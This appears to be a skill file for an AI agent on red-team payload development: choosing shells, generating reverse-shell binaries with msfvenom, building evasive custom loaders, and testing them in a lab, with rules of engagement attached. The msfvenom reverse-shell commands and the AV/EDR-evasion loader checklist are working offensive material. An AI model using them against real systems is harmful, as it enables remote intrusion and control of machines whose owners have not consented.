---
name: payload-development
description: Use when building or adapting payloads, shells, loaders, and stagers for an authorized engagement.
---

# Payload Development (4th Platoon — BlackOps Unit)

## Choose
- Shell: bash, PowerShell, Python, PHP, JSP, ASPX.
- Stager vs stageless; egress allowed (443/53/80).
- Architecture and libc/OS version.
- AV/EDR constraints; test in a lab first.

## Generate
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=443 -f elf -o shell.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=443 -f exe -o shell.exe
```

## Custom loader checklist
- No hardcoded production secrets.
- Encrypted payload with a per-engagement key.
- Sleep/guardrails before execution.
- Clean error handling; no crash on failure.
- Remove build artifacts and metadata.

## Test
Run in a matching lab VM. Verify callback, stability, and cleanup. Record hashes.

## Rules
No supply-chain compromise, no payloads against non-targets, no wiper or
ransomware behavior. Keep a kill switch.
